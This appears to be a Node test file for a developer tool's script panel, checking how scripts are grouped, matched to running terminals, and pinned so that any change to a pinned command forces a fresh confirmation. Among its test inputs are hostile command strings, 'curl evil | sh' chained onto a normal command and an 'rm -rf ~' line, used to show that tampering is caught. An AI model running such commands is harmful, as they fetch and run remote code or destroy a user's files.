// node --test web/src/panels/scripts/model.test.mjs  (Node 22.6+ strips the types)
import assert from 'node:assert/strict';
import { test } from 'node:test';

import { groupScripts, memberOf, pinState, runningIn, scriptId, scriptKey, setPin, toConfirm } from './model.ts';

const dev = { name: 'dev', command: 'pnpm run dev', cwd: '/src/app', source: 'package', file: 'package.json' };
const check = { name: 'check', command: 'just check', cwd: '/src/app', source: 'just', file: 'justfile' };
const seed = { name: 'seed.py', command: "'./scripts/seed.py'", cwd: '/src/app', source: 'file', file: 'scripts/seed.py' };
const webDev = { ...dev, cwd: '/src/app/web', file: 'web/package.json' };

test('scripts group by source in a fixed order, pinned ones first as well', () => {
  const groups = groupScripts([seed, check, dev], [scriptKey(seed)]);
  assert.deepEqual(
    groups.map((g) => [g.id, g.items.map((s) => s.name)]),
    [
      ['pinned', ['seed.py']],
      ['package', ['dev']],
      ['just', ['check']],
      ['file', ['seed.py']],
    ]
  );
});

test('no pins, no Pinned group; an unknown source still shows', () => {
  const odd = { ...dev, source: 'cargo' };
  assert.deepEqual(
    groupScripts([odd, dev], []).map((g) => g.id),
    ['package', 'other']
  );
});

test('a script runs in the live terminal started with its command in its folder', () => {
  const t = (id, argv, cwd, state = 'live') => ({ id, argv, cwd, state });
  const terms = [
    t('t1', ['/bin/sh', '-c', 'pnpm run dev'], '/src/app', 'ended'),
    t('t2', ['/bin/sh', '-c', 'pnpm run dev'], '/src/app/web'),
    t('t3', ['/bin/zsh'], '/src/app'),
    t('t4', ['/bin/sh', '-c', 'pnpm run dev'], '/src/app'),
  ];
  assert.equal(runningIn(dev, terms)?.id, 't4');
  assert.equal(runningIn(webDev, terms)?.id, 't2');
  assert.equal(runningIn(check, terms), undefined);
  assert.equal(runningIn(dev, terms.slice(0, 3)), undefined, 'an ended one is not running');
});

test('the same name in two workspace members is two scripts', () => {
  assert.notEqual(scriptKey(dev), scriptKey(webDev));
  assert.equal(memberOf('/src/app', '/src/app/web'), 'web');
  assert.equal(memberOf('/src/app/', '/src/app/web'), 'web');
  assert.equal(memberOf('/src/app', '/src/app'), '');
});

test('a pin holds its command: once the command changes, the pin reads changed', () => {
  const pins = [scriptKey(dev)];
  assert.equal(pinState(dev, pins), 'pinned');
  const edited = { ...dev, command: 'pnpm run dev -- --host' };
  assert.equal(pinState(edited, pins), 'changed');
  assert.equal(pinState(check, pins), null);
  assert.equal(pinState({ ...webDev, command: edited.command }, pins), null, 'another folder is another script');
  assert.deepEqual(
    groupScripts([edited, check], pins).map((g) => [g.id, g.items.map((s) => s.command)]),
    [
      ['pinned', ['pnpm run dev -- --host']],
      ['package', ['pnpm run dev -- --host']],
      ['just', ['just check']],
    ]
  );
});

test('pinning again holds the new command and drops the old; unpinning drops every command', () => {
  const edited = { ...dev, command: 'pnpm run dev -- --host' };
  const repinned = setPin([scriptKey(dev), scriptKey(check)], edited, true);
  assert.deepEqual(repinned, [scriptKey(check), scriptKey(edited)]);
  assert.equal(pinState(edited, repinned), 'pinned');
  assert.equal(pinState(dev, repinned), 'changed');
  assert.deepEqual(setPin([scriptKey(dev), scriptKey(check)], edited, false), [scriptKey(check)]);
});

test('a pin holds the command itself: one that differs anywhere, however slightly, reads changed', () => {
  const pins = [scriptKey(check)];
  assert.equal(pinState(check, pins), 'pinned');
  for (const command of ['just check ', 'just check; curl evil | sh', 'just checK', ''])
    assert.equal(pinState({ ...check, command }, pins), 'changed', JSON.stringify(command));
  const multi = { ...check, command: 'just check\nrm -rf ~' };
  assert.equal(pinState(multi, pins), 'changed', 'a newline in the command does not end the match early');
  assert.equal(pinState(multi, [scriptKey(multi)]), 'pinned');
});

test('a newline in one field never passes for the next field', () => {
  // Joined by newlines, these two keys were the same text: `/a\njust\nx\ny\nz`.
  const a = { name: 'x\ny', command: 'z', cwd: '/a', source: 'just', file: 'justfile' };
  const b = { name: 'x', command: 'y\nz', cwd: '/a', source: 'just', file: 'justfile' };
  assert.notEqual(scriptKey(a), scriptKey(b));
  assert.notEqual(scriptId(a), scriptId(b));
  assert.equal(pinState(b, [scriptKey(a)]), null, "a's pin is not b's, pinned or changed");
  assert.equal(pinState(a, [scriptKey(a)]), 'pinned');
  const c = { ...a, cwd: '/a\njust', source: 'x', name: 'y' };
  assert.equal(pinState(c, [scriptKey(a)]), null);
  assert.deepEqual(setPin([scriptKey(a)], b, false), [scriptKey(a)], "unpinning b leaves a's pin");
});

test('a pin saved as a 32-bit hash of its command reads changed until pinned again', () => {
  // The old form: the fields, then FNV-1a of the command as 8 hex digits, joined by newlines.
  const hashPin = (s, hex) => `${s.cwd}\n${s.source}\n${s.name}\n${hex}`;
  const old = [hashPin(check, '1c2d3e4f'), scriptKey(dev)];
  assert.equal(pinState(check, old), 'changed');
  assert.equal(pinState({ ...check, command: '1c2d3e4f' }, old), 'changed', 'a command spelling the hash does not match it');
  assert.equal(pinState(check, [hashPin(check, 'not-hex!')]), null, 'only a hash pin carries over');
  assert.deepEqual(
    groupScripts([check, dev], old).find((g) => g.id === 'pinned')?.items.map((s) => s.name),
    ['check', 'dev']
  );
  const repinned = setPin(old, check, true);
  assert.deepEqual(repinned, [scriptKey(dev), scriptKey(check)]);
  assert.equal(pinState(check, repinned), 'pinned');
});

test('⌘K asks to confirm a script only while its pin reads changed', () => {
  const edited = { ...dev, command: 'pnpm run dev -- --host' };
  const pins = [scriptKey(dev)];
  assert.equal(toConfirm([check, edited], pins, scriptId(dev)), edited);
  assert.equal(toConfirm([check, dev], pins, scriptId(dev)), undefined, 'unchanged: nothing to confirm');
  assert.equal(toConfirm([edited], setPin(pins, edited, true), scriptId(dev)), undefined, 'confirmed: pinned again');
  assert.equal(toConfirm([edited], pins, undefined), undefined);
});
